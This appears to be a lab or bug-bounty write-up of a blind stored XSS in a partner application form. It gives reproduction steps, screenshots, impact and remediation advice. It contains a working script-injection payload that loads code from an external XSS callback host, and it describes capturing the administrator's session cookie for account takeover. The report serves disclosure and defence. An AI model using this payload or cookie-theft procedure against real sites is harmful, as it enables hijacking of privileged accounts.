## Blind XSS - PartnerHub Partner Portal

## Title
BLIND STORED XSS IN PARTNER APPLICATION FORM

## Description
**Affected URL:** `https://partnerhub.pwnedbox.site/`

A blind stored Cross-Site Scripting (XSS) vulnerability exists in the "Apply to Partner" feature of the application. User input submitted through the partner application fields is stored server-side without sanitization and rendered back unencoded when an administrator views the submitted application in the admin panel. Because the attacker cannot directly observe the execution (it only fires in a privileged user's browser), an out-of-band XSS callback service was used to confirm execution, and the captured session cookie demonstrates full account takeover.

This is a security issue because the injected script is persisted in the application data and executes in the administrator's browser context, with the administrator's session privileges, when the application is viewed, without the attacker needing visibility into the admin panel.

## Steps to Reproduce
1. Open `https://partnerhub.pwnedbox.site/` and navigate to the "Apply to Partner" option.
2. Enter the payload `'"><script src=https://xss.report/c/navi></script>` into all available fields of the partner application form and submit.
3. Log in to the lab's admin interface.
4. Open the submitted partner application and inspect the page source code.
5. Observe that the stored payload executes in the administrator's browser, loading the external script from the XSS callback domain.
6. Check the XSS callback dashboard (xss.report) and confirm that a callback was captured, including the administrator's session cookie.
7. Use the captured session cookie to authenticate as the administrator, confirming full account takeover.

## POC

Step 1: Submit the partner application form with payload `'"><script src=https://xss.report/c/navi></script>` in all available fields.

<img width="959" height="517" alt="image" src="https://github.com/user-attachments/assets/8c636338-e3dc-4ca2-b13b-c6802c2e80b9" />
<img width="955" height="450" alt="image" src="https://github.com/user-attachments/assets/4c611723-2656-4782-90b8-272517c5e652" />

Step 2: Log in to the admin panel, open the submitted application, and inspect the source code.

<img width="956" height="485" alt="image" src="https://github.com/user-attachments/assets/396c3a72-49a7-4029-98db-6e89dec3db07" />
<img width="959" height="358" alt="image" src="https://github.com/user-attachments/assets/2765fb7c-a387-4114-8654-bef2299885bc" />

Step 3: Check the XSS callback dashboard for the captured request and session cookie.

<img width="719" height="516" alt="image" src="https://github.com/user-attachments/assets/72263656-23d8-4378-825f-dbbb90a788d9" />

Use the captured cookie to access the admin account.

**Result:** The unsanitized payload is stored server-side and executes when viewed by the administrator, loading the external script, capturing the admin's session cookie, and allowing full admin account takeover using that cookie, confirming blind stored XSS.

## Impact
1. Attacker-controlled script executes in the administrator's browser session.
2. Admin session cookie is captured, enabling full account takeover.
3. Attacker gains complete control of the administrator's account and privileges.
4. Attacker gains visibility into privileged admin panel content/actions via the callback.
5. The attacker can pivot to further attacks using the compromised admin session.

## Remediation
1. Apply output encoding to all partner application fields wherever they are rendered, especially in the admin panel.
2. Sanitize and validate input server-side before storing it, rejecting HTML/script content.
3. Set `HttpOnly`, `Secure`, and `SameSite` flags on session cookies to prevent cookie theft via XSS.
4. Enforce a strict CSP to block loading of external scripts and inline script execution.
5. Treat all user-submitted content as untrusted, including in internal/admin-only views.
